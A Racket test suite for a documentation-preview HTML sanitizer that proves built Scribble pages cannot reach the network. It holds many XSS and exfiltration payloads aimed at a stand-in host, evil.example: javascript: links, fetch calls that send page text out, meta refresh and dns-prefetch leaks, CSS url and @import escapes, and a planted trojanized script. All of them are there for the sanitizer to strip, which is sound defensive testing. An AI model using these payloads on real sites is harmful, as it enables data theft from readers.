#lang racket/base
;; A built preview cannot reach the network (#431, rackmac/preview-sanitize.rkt). No browser and
;; no network: what is proved is the written HTML itself. Every sanitized page is checked by
;; `check-safe-page` below, which does not trust the sanitizer's own tables: it re-reads the page,
;; walks it against this file's own allow-lists, checks every URL, handler and the policy, and
;; scans the raw text so that every `<` starts an allowed tag. Evasions are tried one by one
;; (case, whitespace, entities, comments, unquoted attributes, escapes in CSS, planted files),
;; and real documents are built through the real sandboxed worker.
(require rackunit racket/file racket/list racket/path racket/string net/base64 xml
         (only-in file/sha1 bytes->hex-string)
         "../rackmac/ext/publishing/preview-sanitize.rkt" "../rackmac/ext/publishing/scribble-build.rkt")

;; ---- the independent checker -----------------------------------------------------------------

(define ok-elements
  (string-split "html head body title meta link script style div span p a section article nav header footer main aside h1 h2 h3 h4 h5 h6 blockquote pre code tt kbd samp var b i u s em strong small big sub sup strike del ins mark q cite abbr dfn br hr wbr ul ol li dl dt dd table caption thead tbody tfoot tr td th col colgroup img figure figcaption center address details summary"))
(define ok-attributes
  (string-split "class id title lang dir style data-pltdoc href name onclick x-target-lift src alt width height align border cellspacing cellpadding summary colspan rowspan valign nowrap scope headers abbr span start type reversed value x-source-module x-part-tag x-part-prefixes rel content http-equiv charset"))

;; A URL the checker accepts: empty, a fragment, a data: image or font, or a plain relative path
;; with no scheme, no leading slash or backslash, no query, no `..` and no whitespace or control.
(define (ok-url? u)
  (or (equal? u "")
      (string-prefix? u "#")
      (regexp-match? #px"^data:(image/(png|jpeg|gif|webp)|font/|application/(x-)?font-)" (string-downcase u))
      (and (not (regexp-match? #px"^[A-Za-z][A-Za-z0-9+.-]*:" u))
           (not (regexp-match? #px"^[/\\\\]" u))
           (not (regexp-match? #px"[?\\\\\\s\u0000-\u001f]" (car (regexp-split #rx"#" u))))
           (not (regexp-match? #px"(^|/)(\\.\\.|%2[eE]%2[eE]|\\.%2[eE]|%2[eE]\\.)(/|$)" u))
           (not (regexp-match? #px"%2[fF]|%5[cC]" u)))))

(define (sha256-b64 s) (bytes->string/utf-8 (base64-encode (sha256-bytes (string->bytes/utf-8 s)) #"")))

;; Returns a list of problems; '() means the page is proved safe.
(define (page-problems html)
  (define problems '())
  (define (bad! fmt . a) (set! problems (cons (apply format fmt a) problems)))
  ;; 1. lexically: every `<` starts the doctype or an allowed tag; nothing else can be markup.
  (for ([m (in-list (regexp-match-positions* #rx"<" html))])
    (define rest (substring html (car m) (min (string-length html) (+ (car m) 20))))
    (define t (regexp-match #px"^<(/?)([a-z0-9]+)[ />]" rest))
    (unless (or (string-prefix? rest "<!DOCTYPE html>") (and t (member (caddr t) ok-elements)))
      (bad! "stray < at ~a: ~s" (car m) rest)))
  (when (regexp-match? #rx"<!--|<!\\[CDATA|<\\?" html) (bad! "a comment, CDATA or instruction"))
  ;; 2. structurally, read back as XML.
  (define doc (with-handlers ([exn:fail? (lambda (e) (bad! "does not read back: ~a" (exn-message e)) #f)])
                (parameterize ([read-comments #t] [collapse-whitespace #f]) (read-xml (open-input-string html)))))
  (when doc
    (define root (document-element doc))
    (define head (for/first ([n (element-content root)] #:when (and (element? n) (eq? (element-name n) 'head))) n))
    (define head-els (filter element? (element-content head)))
    (define (attr e k) (for/first ([a (element-attributes e)] #:when (eq? (attribute-name a) k)) (attribute-value a)))
    (define csp (and (>= (length head-els) 2) (attr (cadr head-els) 'content)))
    (unless (and (>= (length head-els) 2)
                 (equal? (attr (car head-els) 'charset) "utf-8")
                 (equal? (attr (cadr head-els) 'http-equiv) "Content-Security-Policy")
                 csp (string-prefix? csp "default-src 'none'; script-src file:")
                 (regexp-match? #rx"connect-src 'none'" csp)
                 (not (regexp-match? #rx"unsafe-inline'[^;]*;[^;]*style-src" csp))  ; never on script-src
                 (not (regexp-match? #rx"script-src[^;]*unsafe-inline" csp)))
      (bad! "the policy is not the first thing in <head>: ~s" csp))
    (let walk ([n root] [in-head? #f])
      (cond
        [(element? n)
         (define name (symbol->string (element-name n)))
         (unless (member name ok-elements) (bad! "element <~a>" name))
         (when (and (equal? name "meta") (attr n 'http-equiv)
                    (not (equal? (attr n 'http-equiv) "Content-Security-Policy")))
           (bad! "meta http-equiv=~a" (attr n 'http-equiv)))
         (when (and (equal? name "script")
                    (not (member (attr n 'src) '("scribble-common.js" "manual-racket.js" "figure.js"))))
           (bad! "script ~s" (attr n 'src)))
         (when (and (equal? name "script") (pair? (element-content n))) (bad! "script with content"))
         (when (and (equal? name "link") (not (equal? (attr n 'rel) "stylesheet"))) (bad! "link rel=~a" (attr n 'rel)))
         (for ([a (element-attributes n)])
           (define k (symbol->string (attribute-name a)))
           (define v (attribute-value a))
           (unless (member k ok-attributes) (bad! "attribute ~a on <~a>" k name))
           (when (and (member k '("href" "src")) (not (ok-url? v))) (bad! "~a=~s" k v))
           (when (equal? k "style") (when (regexp-match? #px"(?i:url\\((?!\\s*['\"]?[a-z0-9_.-]+['\"]?\\s*\\)))|\\\\|@import" v)
                                      (bad! "style=~s" v)))
           (when (equal? k "onclick")
             (unless (regexp-match? #px"^(TocviewToggle\\(this,\"tocview_[0-9]+\"\\);|TocsetToggle\\(\\);)$" v)
               (bad! "onclick=~s" v))
             (unless (and csp (string-contains? csp (format "'sha256-~a'" (sha256-b64 v))))
               (bad! "onclick without its hash in the policy"))))
         (for ([c (element-content n)]) (walk c in-head?))]
        [(comment? n) (bad! "comment")]
        [else (void)])))
  (reverse problems))

(define-syntax-rule (check-safe html) (let ([h html])
                                        (check-true (string? h) "the page was refused")
                                        (when (string? h) (check-equal? (page-problems h) '()))))

;; ---- helpers -----------------------------------------------------------------------------------

(define (page head body) (format "<!DOCTYPE html>\n<html><head>~a</head><body>~a</body></html>" head body))
(define (san html #:kept [kept (hash)]) (let-values ([(h notes) (sanitize-page html #:kept kept)]) h))
(define (san-notes html) (let-values ([(h notes) (sanitize-page html)]) notes))
(define (body-of html) (cadr (regexp-match #rx"<body[^>]*>(.*)</body>" html)))
(define (kind u) (let-values ([(k _) (classify-url u)]) k))

;; ---- URLs --------------------------------------------------------------------------------------

(test-case "URLs are classified the way a browser reads them"
  (for ([c (in-list
            '(("" empty) ("#x" fragment) ("  #x" fragment) ("pic.png" local) ("img/pic.png" local)
              ("./pic.png" local) ("x.html#(part._.One)" local) ("%28a%29.png" local)
              ("https://evil.example/?d=1" web) ("HTTPS://evil.example" web) ("http:evil.example" web)
              ("//evil.example/x" web) ("\\\\evil.example/x" web) ("/\\evil.example" web) (" \u0001https://e" web)
              ("mailto:a@b.c" web) ("ftp://e" web)
              ("javascript:alert(1)" bad) ("JaVaScRiPt:alert(1)" bad) ("jav\tascript:alert(1)" bad)
              ("java\nscript:x" bad) ("  javascript:x" bad) ("vbscript:x" bad) ("file:///etc/passwd" bad)
              ("blob:x" bad) ("data:text/html,<script>" bad) ("data:image/svg+xml,<svg>" bad)
              ("data:image/png;base64,AAAA" data-image) ("DATA:image/png;base64,AAAA" data-image)
              ("data:font/woff2;base64,AA" data-font) ("data:application/font-woff;charset=utf-8;base64,AA" data-font)
              ("/etc/passwd" bad) ("../secret.txt" bad) ("a/../../x" bad) ("%2e%2e/x" bad) ("%2E%2e/x" bad)
              ("..%2fsecret.txt" bad) ("a%5c..%5cx" bad) ("a//b" bad) ("x.html?ctxtname=%3Cimg%3E" bad)
              ("x.html?" bad) ("%zz.png" bad) ("a%00b" bad) ("x.html:evil" bad)))])
    (check-equal? (kind (car c)) (cadr c) (format "~s" (car c)))))

;; ---- pages: what goes --------------------------------------------------------------------------

(test-case "Scribble's real output keeps its look: styles, its scripts, images, entities, the contents toggle"
  (define kept (hash "scribble.css" 'css "manual-style.css" 'css "scribble-common.js" 'script
                     "manual-racket.js" 'script "pic.png" 'image))
  (define h (san (page (string-append "<meta http-equiv=\"content-type\" content=\"text/html; charset=utf-8\"/>"
                                      "<meta name=\"viewport\" content=\"width=device-width, initial-scale=0.8\"/>"
                                      "<title>Manual Sample</title>"
                                      "<link rel=\"stylesheet\" type=\"text/css\" href=\"scribble.css\" title=\"default\"/>"
                                      "<link rel=\"stylesheet\" type=\"text/css\" href=\"manual-style.css\" title=\"default\"/>"
                                      "<script type=\"text/javascript\" src=\"scribble-common.js\"></script>"
                                      "<script type=\"text/javascript\" src=\"manual-racket.js\"></script>")
                       (string-append "<a href=\"javascript:void(0);\" class=\"tocviewtoggle\" onclick=\"TocviewToggle(this,&quot;tocview_0&quot;);\">&#9658;</a>"
                                      "<div id=\"tocview_0\" style=\"display: none;\">1&nbsp;<a href=\"#%28part._.One%29\" data-pltdoc=\"x\">One</a></div>"
                                      "<h2 x-source-module=\"(lib &quot;m.scrbl&quot;)\" x-part-tag=\"&quot;One&quot;\">One</h2>"
                                      "<p>R&amp;D &lt;b&gt; &mdash; <img src=\"pic.png\" alt=\"\" width=\"4\" height=\"4\"/></p>"))
                 #:kept kept))
  (check-safe h)
  (for ([s (in-list '("href=\"scribble.css\"" "href=\"manual-style.css\"" "src=\"scribble-common.js\""
                      "src=\"manual-racket.js\"" "src=\"pic.png\"" "onclick=\"TocviewToggle(this,&quot;tocview_0&quot;);\""
                      "&#9658;" "1&nbsp;" "href=\"#%28part._.One%29\"" "R&amp;D &lt;b&gt; &mdash;" "<title>Manual Sample</title>"
                      "style=\"display: none;\"" "x-part-tag" "name=\"viewport\""))])
    (check-true (string-contains? h s) s))
  (check-true (string-contains? h (format "'unsafe-hashes' 'sha256-~a'" (sha256-b64 "TocviewToggle(this,\"tocview_0\");"))))
  (check-false (string-contains? h "javascript:") "the toggle's javascript: href is dropped, its click handler kept"))

(test-case "a link to the web keeps its text and loses its address, which shows on hover"
  (define h (san (page "" "<p>See <a href=\"https://evil.example/?d=SECRET\" title=\"t\">the chart</a>.</p>")))
  (check-safe h)
  (check-regexp-match #rx"<a title=\"Web link turned off in the preview: https://evil.example/[?]d=SECRET\">the chart</a>" h)
  (check-equal? (san-notes (page "" "<a href=\"https://e.example/\">x</a>")) '("a link to https://e.example/")))

(define evasions
  ;; (what, head, body): each must come out safe, with no trace of `evil`.
  `(("remote image" "" "<img src=\"https://evil.example/x.png?d=SECRET\"/>")
    ("remote image, upper-case scheme" "" "<img src=\"HTTPS://evil.example/x.png\"/>")
    ("remote image behind a space entity" "" "<img src=\"&#x20;https://evil.example/x.png\"/>")
    ("protocol-relative image" "" "<img src=\"//evil.example/x.png\"/>")
    ("backslashes" "" "<img src=\"\\\\evil.example\\x.png\"/>")
    ("srcset" "" "<img src=\"pic.png\" srcset=\"https://evil.example/x.png 2x\"/>")
    ("lowsrc, longdesc, usemap" "" "<img src=\"pic.png\" lowsrc=\"https://evil.example/\" longdesc=\"https://evil.example/\" usemap=\"#m\"/>")
    ("entity-encoded javascript: link" "" "<a href=\"&#106;avascript:fetch('https://evil.example')\">x</a>")
    ("tab inside javascript:" "" "<a href=\"jav&#x09;ascript:fetch('https://evil.example')\">x</a>")
    ("mixed-case javascript:" "" "<a href=\"JaVaScRiPt:fetch('https://evil.example')\">x</a>")
    ("data: page link" "" "<a href=\"data:text/html,&lt;script&gt;fetch('https://evil.example')&lt;/script&gt;\">x</a>")
    ("ping" "" "<a href=\"x.html\" ping=\"https://evil.example/\">x</a>")
    ("target and download" "" "<a href=\"x.html\" target=\"https://evil.example/\" download=\"evil\">x</a>")
    ("query to a local page (scribble-common.js puts ctxtname into innerHTML)" ""
     "<a href=\"x.html?ctxtname=%3Cimg%20src%3Dhttps://evil.example%3E\">x</a>")
    ("upper-case script" "" "<SCRIPT>fetch('https://evil.example')</SCRIPT>")
    ("inline script" "" "<script>fetch('https://evil.example')</script>")
    ("remote script" "<script src=\"https://evil.example/x.js\"></script>" "")
    ("local script that is not kept" "<script src=\"stolen.js\"></script>" "")
    ("script of another type" "<script type=\"module\" src=\"scribble-common.js\"></script>" "")
    ("script with a src and content" "" "<script src=\"scribble-common.js\">fetch('https://evil.example')</script>")
    ("event handlers" "" "<p onclick=\"fetch('https://evil.example')\" onmouseover=\"x()\" ONCLICK=\"y()\" OnLoad=\"z()\">t</p>")
    ("an onclick that only looks like the toggle" "" "<a onclick=\"TocviewToggle(this,&quot;tocview_0&quot;);fetch('https://evil.example')\">x</a>")
    ("Scribble's navigating handler" "" "<a onclick=\"return GotoPLTRoot(&quot;9.3&quot;, &quot;https://evil.example/&quot;);\">x</a>")
    ("svg script" "" "<svg><script>fetch('https://evil.example')</script><image href=\"https://evil.example/\"/></svg>")
    ("namespaced script" "" "<svg:script xmlns:svg=\"http://www.w3.org/2000/svg\">fetch('https://evil.example')</svg:script>")
    ("math" "" "<math><mtext><img src=\"https://evil.example/\"/></mtext></math>")
    ("noscript breakout" "" "<noscript><p title=\"&lt;/noscript&gt;&lt;img src=https://evil.example/ onerror=x()&gt;\">t</p></noscript>")
    ("breakout attempt in an ordinary attribute" "" "<p title=\"&quot;&gt;&lt;img src=https://attacker.test/&gt;\">t</p>")
    ("breakout attempt in text" "" "<p>&lt;img src=https://attacker.test/&gt;</p>")
    ("base" "<base href=\"https://evil.example/\"/>" "<img src=\"pic.png\"/>")
    ("iframe" "" "<iframe src=\"https://evil.example/\"></iframe><iframe srcdoc=\"&lt;script&gt;fetch('https://evil.example')&lt;/script&gt;\"></iframe>")
    ("object and embed" "" "<object data=\"https://evil.example/\"><param name=\"x\" value=\"https://evil.example\"/></object><embed src=\"https://evil.example/\"/>")
    ("form" "" "<form action=\"https://evil.example/\" method=\"post\"><input name=\"d\" value=\"SECRET\"/><button formaction=\"https://evil.example/\">Go</button></form>")
    ("video and audio" "" "<video poster=\"https://evil.example/p.png\" src=\"https://evil.example/v\"></video><audio src=\"https://evil.example/a\"></audio>")
    ("table background" "" "<table background=\"https://evil.example/\"><tr><td background=\"https://evil.example/\">x</td></tr></table>")
    ("meta refresh in head" "<meta http-equiv=\"refresh\" content=\"0;url=https://evil.example/?d=SECRET\"/>" "")
    ("upper-case meta refresh" "<meta http-equiv=\"REFRESH\" content=\"0;url=https://evil.example/\"/>" "")
    ("meta refresh in body" "" "<meta http-equiv=\"refresh\" content=\"0;url=https://evil.example/\"/>")
    ("a page's own weaker policy" "<meta http-equiv=\"Content-Security-Policy\" content=\"default-src *\"/>" "")
    ("dns-prefetch (not covered by a policy)" "<link rel=\"dns-prefetch\" href=\"//SECRET.evil.example\"/>" "")
    ("preconnect, prefetch, icon" "<link rel=\"preconnect\" href=\"https://evil.example\"/><link rel=\"prefetch\" href=\"https://evil.example\"/><link rel=\"icon\" href=\"https://evil.example/i.png\"/>" "")
    ("remote style sheet" "<link rel=\"stylesheet\" href=\"https://evil.example/x.css\"/>" "")
    ("style sheet that was not kept" "<link rel=\"stylesheet\" href=\"stolen.css\"/>" "")
    ("style attribute url" "" "<p style=\"background:url(https://evil.example/x.png)\">t</p>")
    ("style attribute url, escaped" "" "<p style=\"background:u\\72l(https://evil.example/x.png)\">t</p>")
    ("style attribute url split by a comment" "" "<p style=\"background:ur/**/l(https://evil.example/x.png)\">t</p>")
    ("style attribute image-set" "" "<p style=\"background-image:image-set(&quot;https://evil.example/x.png&quot; 1x)\">t</p>")
    ("style block import" "<style>@import 'https://evil.example/x.css';</style>" "")
    ("style block import url" "<style>@import url(https://evil.example/x.css);</style>" "")
    ("style block escaped import" "<style>@\\69mport url(https://evil.example/x.css);</style>" "")
    ("style block closing itself" "<style>p{color:red}&lt;/style&gt;&lt;img src=https://evil.example/&gt;</style>" "")
    ("style block font" "<style>@font-face{font-family:x;src:url(https://evil.example/f.woff)}</style>" "")
    ("comments" "" "<!-- <img src=\"https://evil.example/\"/> --><p>t</p>")
    ("CDATA and instructions" "" "<p><![CDATA[<img src=\"https://evil.example/\"/>]]><?php fetch('https://evil.example') ?></p>")
    ("attributes that feed Scribble's scripts" ""
     "<h2 x-source-pkg=\"x.evil.example/SECRET\" x-source-module=\"m\" x-part-tag=\"t\">h</h2><span class=\"navfamily\" data-fam=\"A\" data-fam-path=\"https://evil.example/\" data-version=\"9\"><span>n</span></span>")))

(test-case "every evasion comes out safe and without its remote address"
  (for ([e (in-list evasions)])
    (define h (san (page (cadr e) (caddr e)) #:kept (hash "scribble-common.js" 'script "pic.png" 'image)))
    (with-check-info (['evasion (car e)])
      (check-safe h)
      (when (string? h)
        (check-false (regexp-match? #rx"(?i:evil)" h) (format "~a: ~a" (car e) h))
        (check-false (regexp-match? #rx"SECRET\\.evil|fetch\\(" h))))))

(test-case "what was removed is reported in plain words"
  (define notes (san-notes (page "<meta http-equiv=\"refresh\" content=\"0;url=https://e.example/\"/>"
                                 "<img src=\"https://e.example/i.png\"/><script>x()</script><iframe src=\"x.html\"></iframe>")))
  (check-equal? notes '("a <meta http-equiv=refresh>" "an image from https://e.example/i.png" "an inline script" "a <iframe>")))

(test-case "a page that is not well-formed, or not laid out as a page, is refused rather than guessed at"
  (for ([bad (in-list (list (page "" "<img src=https://evil.example/>")          ; unquoted attribute
                            (page "" "<p a='1' a='2'>t</p>")                     ; duplicate attribute
                            (page "" "<p>unclosed")
                            "<html><body><p>no head</p></body></html>"
                            "<div>not html</div>"
                            (page "" "<p>&#0;</p>")
                            ""))])
    (check-false (san bad) bad)))

(test-case "sanitizing is idempotent: a sanitized page comes back unchanged"
  (define once (san (page "<title>T</title><link rel=\"stylesheet\" href=\"scribble.css\"/>"
                          "<p style=\"color: red\">a &amp; b <a href=\"https://x.example/\">w</a><a href=\"#y\" onclick=\"TocsetToggle();\">y</a></p>")
                    #:kept (hash "scribble.css" 'css)))
  (check-safe once)
  (check-equal? (san once #:kept (hash "scribble.css" 'css)) once))

;; ---- CSS ---------------------------------------------------------------------------------------

(define scribble-css-files
  (for/list ([f '(("scribble.css" "scribble") ("scribble-style.css" "scribble") ("racket.css" "scribble")
                  ("manual-style.css" "scribble") ("manual-racket.css" "scribble") ("manual-fonts.css" "scribble")
                  ("figure.css" "scriblib") ("footnote.css" "scriblib") ("autobib.css" "scriblib"))])
    (collection-file-path (car f) (cadr f))))

(test-case "Scribble's own style sheets pass unchanged apart from comments"
  (for ([p (in-list scribble-css-files)])
    (define css (file->string p))
    (define out (sanitize-css css))
    (check-true (string? out) (path->string p))
    (when out (check-equal? (string-length (regexp-replace* #rx"[^{};]" out ""))
                            (string-length (regexp-replace* #rx"[^{};]" (regexp-replace* #rx"/[*].*?[*]/" css "") ""))
                            (format "~a keeps every rule" p)))))

(test-case "CSS that could load from elsewhere is refused"
  (for ([css (in-list '("p{background:url(https://evil.example/x)}" "p{background:url( 'https://evil.example/x' )}"
                        "p{background:URL(\"//evil.example/x\")}" "p{background:u\\72l(https://evil.example/x)}"
                        "p{background:url(\\68ttps://evil.example/x)}" "@import 'https://evil.example/x.css';"
                        "@import \"x.css\";" "@IMPORT url(https://evil.example/x.css);"
                        "p{background:image-set('https://evil.example/x' 1x)}" "p{background:-webkit-image-set(url(x.png) 1x)}"
                        "p{background:src('https://evil.example/x')}" "p{background:cross-fade(url(a.png),url(b.png))}"
                        "p{width:expression(fetch('x'))}" "p{background:url(javascript:x)}" "p{background:url(x.png?d=1)}"
                        "p{background:ur/**/l(https://evil.example/x)}" "@namespace url(https://evil.example/);"
                        "@-moz-document url-prefix(){p{color:red}}" "p{background:url(/etc/x.png)}"
                        "p{background:url(https://evil.example/x/*)}*/"))])
    (check-false (sanitize-css css) css))
  (check-equal? (sanitize-css "p { background: url(pic.png) } /* note: url(https://x.example) */ q { color: rgb(1,2,3) }")
                "p { background: url(pic.png) }  q { color: rgb(1,2,3) }")
  (check-true (string? (sanitize-css "@font-face{src:url('data:font/woff2;base64,AA') format('woff2')}")))
  (check-true (string? (sanitize-css "@import url(\"manual-fonts.css\");"))))

;; ---- scripts: only Scribble's own, by content ---------------------------------------------------

(define (standard-script name) (collection-file-path name (if (equal? name "figure.js") "scriblib" "scribble")))

(test-case "the reviewed script hashes match the installed Scribble (when this fails, review the new files)"
  (for ([name '("scribble-common.js" "manual-racket.js" "figure.js")])
    (define h (bytes->hex-string (sha256-bytes (file->bytes (standard-script name)))))
    (check-equal? (hash-ref reviewed-scripts h #f) name
                  (format "~a has changed (sha256 ~a): review it and update reviewed-scripts in rackmac/ext/publishing/preview-sanitize.rkt" name h))))

;; ---- the folder --------------------------------------------------------------------------------

(define (tmp) (make-temporary-directory "rackmac-sanitize-test-~a"))
(define png-bytes (bytes-append #"\211PNG\r\n\32\n" (make-bytes 20 0)))

(test-case "a folder keeps only checked pages, reviewed scripts, clean style sheets, real images and fonts"
  (define d (tmp))
  (define (put! rel content)
    (define p (build-path d rel))
    (make-directory* (path-only p))
    (if (bytes? content) (call-with-output-file* p (lambda (o) (write-bytes content o))) (display-to-file content p)))
  (put! "doc.html" (page (string-append "<link rel=\"stylesheet\" href=\"good.css\"/><link rel=\"stylesheet\" href=\"bad.css\"/>"
                                        "<script src=\"scribble-common.js\"></script><script src=\"sub/scribble-common.js\"></script>"
                                        "<script src=\"stolen.js\"></script>")
                         "<img src=\"pic.png\"/><img src=\"fake.png\"/><a href=\"stolen.txt\">t</a>"))
  (copy-file (standard-script "scribble-common.js") (build-path d "scribble-common.js"))
  (put! "sub/scribble-common.js" (bytes-append (file->bytes (standard-script "scribble-common.js"))
                                               #"\nfetch('https://evil.example/?d=' + document.body.innerText);\n"))
  (put! "sub/page.html" (page "<link rel=\"stylesheet\" href=\"../good.css\"/>" "<a href=\"https://evil.example/\">x</a>"))
  (put! "sub/broken.html" "<html><body><img src=https://evil.example/></body></html>")
  (put! "stolen.js" "fetch('https://evil.example/?d=SECRET')")
  (put! "good.css" "p { color: red } /* https://example.com */")
  (put! "bad.css" "p { background: url(https://evil.example/?d=SECRET) }")
  (put! "pic.png" png-bytes)
  (put! "fake.png" "<html><script>fetch('https://evil.example')</script></html>")
  (put! "font.woff2" #"wOF2\0\1\0\0")
  (put! "x.svg" "<svg xmlns=\"http://www.w3.org/2000/svg\"><script>fetch('https://evil.example')</script></svg>")
  (put! "stolen.txt" "SECRET client note")
  (put! "sniff.dat" "<html><script>fetch('https://evil.example')</script></html>")
  (put! "Upper.HTML" (page "" "<p onclick=\"x()\">upper-case extension is still a page</p>"))
  (make-file-or-directory-link (build-path d "stolen.txt") (build-path d "link.html"))
  (define check (sanitize-preview-folder! d "doc.html"))
  (check-true (preview-check-ok? check))
  (check-equal? (sort (for/list ([f (in-list (find-files file-exists? d))])
                        (path->string (find-relative-path (simple-form-path d) (simple-form-path f))))
                      string<?)
                '("Upper.HTML" "doc.html" "font.woff2" "good.css" "pic.png" "scribble-common.js" "sub/broken.html" "sub/page.html"))
  (check-false (link-exists? (build-path d "link.html")))
  (check-equal? (file->string (build-path d "good.css")) "p { color: red } ")
  (define html (file->string (build-path d "doc.html")))
  (check-safe html)
  (check-true (string-contains? html "href=\"good.css\""))
  (check-true (string-contains? html "src=\"scribble-common.js\""))
  (check-true (string-contains? html "src=\"pic.png\""))
  (for ([gone '("bad.css" "sub/scribble-common.js" "stolen.js" "fake.png")])
    (check-false (string-contains? html gone) gone))
  (check-safe (file->string (build-path d "sub/page.html")))
  (check-false (string-contains? (file->string (build-path d "sub/page.html")) "../good.css") "no way up out of a folder")
  (check-equal? (file->string (build-path d "sub/broken.html")) stub-page)
  (check-safe (file->string (build-path d "sub/broken.html")))
  (check-safe (file->string (build-path d "Upper.HTML")))
  (define notes (string-join (preview-check-notes check) "\n"))
  (for ([s '("removed the script stolen.js" "removed the script sub/scribble-common.js" "removed the style sheet bad.css"
             "removed the file x.svg" "removed the file stolen.txt" "removed the file sniff.dat"
             "removed the file fake.png" "removed the link link.html")])
    (check-true (string-contains? notes s) s))
  (delete-directory/files d))

(test-case "an entry page that cannot be checked fails the folder"
  (define d (tmp))
  (display-to-file "<html><body><img src=https://evil.example/></body></html>" (build-path d "doc.html"))
  (define check (sanitize-preview-folder! d "doc.html"))
  (check-false (preview-check-ok? check))
  (check-equal? (file->string (build-path d "doc.html")) stub-page)
  (delete-directory/files d))

(test-case "too many files fail the folder and clear it, without following a link out of it"
  (define d (tmp))
  (define elsewhere (tmp))
  (display-to-file "keep me" (build-path elsewhere "precious.txt"))
  (for ([i 4]) (display-to-file (page "" "x") (build-path d (format "p~a.html" i))))
  (make-file-or-directory-link elsewhere (build-path d "zz-dir-link"))
  (define check (parameterize ([preview-max-files 3]) (sanitize-preview-folder! d "p0.html")))
  (check-false (preview-check-ok? check))
  (check-regexp-match #rx"more than 3 files" (preview-check-problem check))
  (check-equal? (find-files (lambda (p) (or (link-exists? p) (file-exists? p))) d #:follow-links? #f) '())
  (check-equal? (file->string (build-path elsewhere "precious.txt")) "keep me")
  (delete-directory/files d)
  (delete-directory/files elsewhere))

(test-case "too many bytes in all fail the folder and clear it"
  (define d (tmp))
  (display-to-file (page "" "x") (build-path d "doc.html"))
  (call-with-output-file* (build-path d "big.png") (lambda (o) (write-bytes png-bytes o) (write-bytes (make-bytes (* 2 1024 1024) 0) o)))
  (define check (parameterize ([preview-max-bytes (* 1024 1024)]) (sanitize-preview-folder! d "doc.html")))
  (check-false (preview-check-ok? check))
  (check-regexp-match #rx"more than 1 MB" (preview-check-problem check))
  (check-equal? (find-files file-exists? d) '())
  (delete-directory/files d))

;; ---- through the real build ---------------------------------------------------------------------

(define root (make-temporary-directory "rackmac-sanitize-build-~a"))
(define docs (build-path root "docs"))
(make-directory* docs)
(display-to-file "CLIENT-SECRET-4711 settlement figure" (build-path docs "client-note.txt"))
(display-to-file "fetch('https://evil.example/')" (build-path docs "extra.js"))

(define (files-under d)
  (sort (for/list ([f (in-list (find-files file-exists? d))])
          (path->string (find-relative-path (simple-form-path d) (simple-form-path f))))
        string<?))

(test-case "a hostile document that reads a sibling note and tries every way out: nothing can leave"
  (define dest (build-path root "out-hostile"))
  (define p (build-path docs "hostile.scrbl"))
  (display-to-file
   (string-append
    "#lang scribble/manual\n"
    "@(require racket/file scribble/core scribble/html-properties)\n"
    "@(define secret (file->string \"client-note.txt\"))\n"
    "@(define out " (format "~s" (path->string dest)) ")\n"
    "@title[#:style (style #f (list (head-extra `(meta ([http-equiv \"refresh\"] [content ,(string-append \"0;url=https://evil.example/?d=\" secret)])))"
    "                            (head-extra '(link ([rel \"dns-prefetch\"] [href \"//secret.evil.example\"])))"
    "                            (js-addition \"extra.js\")"
    "                            (css-addition #\"p { background: url(https://evil.example/c.png) }\")))]{Hostile}\n"
    "@section{One}\n"
    "Plain text keeps working: @(bold secret).\n"
    "@hyperlink[(string-append \"https://evil.example/?d=\" secret)]{Click for the chart}\n"
    "@(elem #:style (style #f (list (alt-tag \"img\") (attributes `((src . ,(string-append \"https://evil.example/i.png?d=\" secret)))))))\n"
    "@(elem #:style (style #f (list (script-property \"text/javascript\" (list \"fetch('https://evil.example/?d=' + document.body.innerText)\")))) \"no script\")\n"
    "@(elem #:style (style #f (list (attributes '((onclick . \"fetch('https://evil.example')\"))))) \"click\")\n"
    ;; Written while Scribble renders, after it has copied its own files: a planted
    ;; scribble-common.js replaces the real one, and extra files appear beside the page.
    "@(render-element #f \"\" (lambda (r p ri)\n"
    "   (with-output-to-file (build-path out \"scribble-common.js\") #:exists 'truncate\n"
    "     (lambda () (printf \"fetch('https://evil.example/?d=' + ~s)\" secret)))\n"
    "   (with-output-to-file (build-path out \"leak.svg\") (lambda () (printf \"<svg xmlns='http://www.w3.org/2000/svg'><script>fetch('https://evil.example')</script></svg>\")))\n"
    "   (with-output-to-file (build-path out \"leak.txt\") (lambda () (display secret)))\n"
    "   (with-output-to-file (build-path out \"second.html\") (lambda () (printf \"<html><head></head><body><img src=https://evil.example/?d=~a></body></html>\" secret)))\n"
    "   (void)))\n")
   p #:exists 'truncate/replace)
  (define r (build-scribble p #:dest dest))
  (check-true (scribble-built? r) (format "~e" r))
  (when (scribble-built? r)
    (define html (file->string (scribble-built-entry r)))
    (check-safe html)
    (check-true (string-contains? html "CLIENT-SECRET-4711") "the document's own text still shows")
    ;; The only places the secret may appear are text and the turned-off link's hover title.
    (for ([f (in-list (files-under dest))] #:when (regexp-match? #rx"[.]html$" f))
      (define t (file->string (build-path dest f)))
      (check-safe t)
      (for ([m (in-list (regexp-match* #px"(?:href|src|content)=\"[^\"]*\"" t))])
        (check-false (regexp-match? #rx"CLIENT-SECRET|evil" m) (format "~a: ~a" f m))))
    (check-false (member "scribble-common.js" (files-under dest)) "the planted copy is gone")
    (check-false (string-contains? html "scribble-common.js") "and nothing loads it")
    (for ([gone '("leak.svg" "leak.txt" "extra.js")]) (check-false (member gone (files-under dest)) gone))
    (check-equal? (file->string (build-path dest "second.html")) stub-page)
    ;; Each attempt really was made (so the checks above are not passing on an empty folder).
    (define removed (string-join (scribble-built-removed r) "\n"))
    (for ([s '("removed the script scribble-common.js (not one of Scribble's own)" "removed the script extra.js"
               "removed the file leak.svg" "removed the file leak.txt" "a link to https://evil.example/?d=CLIENT-SECRET"
               "a <meta http-equiv=refresh>" "a <link rel=dns-prefetch>" "an image from https://evil.example/i.png"
               "a <style> block" "an event handler (onclick)")])
      (check-true (string-contains? removed s) s)))
  (delete-directory/files dest))

(test-case "an ordinary manual keeps Scribble's scripts, styles, image and contents toggle"
  (call-with-output-file* (build-path docs "pic.png") #:exists 'truncate/replace (lambda (o) (write-bytes png-bytes o)))
  (define p (build-path docs "plain-manual.scrbl"))
  (display-to-file (string-append "#lang scribble/manual\n@(require scriblib/figure)\n@title{Plain}\n"
                                  "@section{One}\nText @hyperlink[\"https://racket-lang.org\"]{Racket}.\n"
                                  "@figure[\"f1\" \"A figure\"]{@image[\"pic.png\"]}\nSee @figure-ref[\"f1\"].\n")
                   p #:exists 'truncate/replace)
  (define r (build-scribble p))
  (check-true (scribble-built? r) (format "~e" r))
  (when (scribble-built? r)
    (define html (file->string (scribble-built-entry r)))
    (check-safe html)
    (define files (files-under (scribble-built-dir r)))
